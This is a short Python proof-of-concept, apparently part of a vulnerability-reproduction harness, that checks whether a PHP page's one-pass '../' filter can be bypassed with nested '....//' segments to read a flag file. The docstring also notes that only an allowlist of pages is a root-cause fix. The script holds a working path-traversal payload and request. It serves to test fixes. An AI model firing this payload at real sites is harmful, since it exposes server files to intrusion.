"""Variant (class: path traversal / local file include, CWE-22/184) - defeats the one-pass filter.

Same sink and entry point. The upstream filter removes ``../`` in a single pass, so nested
``....//`` segments collapse back to ``../`` after that one pass and traverse out of the web root
to the flag - this variant therefore reproduces on the (filtered) upstream. A plausible bad fix
makes the same filter recursive; recursion keeps removing ``../`` until none remain and blocks
this payload, which is the degenerate blocklist behaviour the control exercises. Only a root-cause
allowlist of permitted pages stops both this and the absolute-path PoC.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# One str_replace('../', '') pass turns each "....//" into "../", re-forming the traversal.
PAYLOAD = "....//....//....//....//....//root/flag.txt"

url = base + "/index.php?page=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
